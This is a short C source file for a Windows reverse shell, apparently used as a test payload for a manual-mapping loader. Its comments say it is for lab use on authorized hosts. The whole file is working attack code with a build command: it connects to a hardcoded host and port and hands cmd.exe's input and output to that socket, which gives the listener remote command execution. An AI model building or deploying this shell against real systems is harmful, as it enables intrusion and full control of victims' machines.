// revshell.c - minimal Winsock reverse shell used as the manual-mapping test payload.
// Lab use only: point TARGET_IP/TARGET_PORT at a host you are authorized to test.
// Build: x86_64-w64-mingw32-gcc revshell.c -o revshell.exe -lws2_32
#include <winsock2.h>
#include <windows.h>
#pragma comment(lib, "ws2_32.lib")

#define TARGET_IP "192.168.132.132"
#define TARGET_PORT 3305

WSADATA wsaData;
SOCKET sock;
struct sockaddr_in addr;
STARTUPINFO si;
PROCESS_INFORMATION pi;

int main(void) {
    WSAStartup(MAKEWORD(2, 2), &wsaData);

    sock = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);

    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    addr.sin_addr.s_addr = inet_addr(TARGET_IP);
    connect(sock, (SOCKADDR *)&addr, sizeof(addr));

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)sock;

    CreateProcess(NULL, "cmd.exe", NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);
    WaitForSingleObject(pi.hProcess, INFINITE);
    return 0;
}
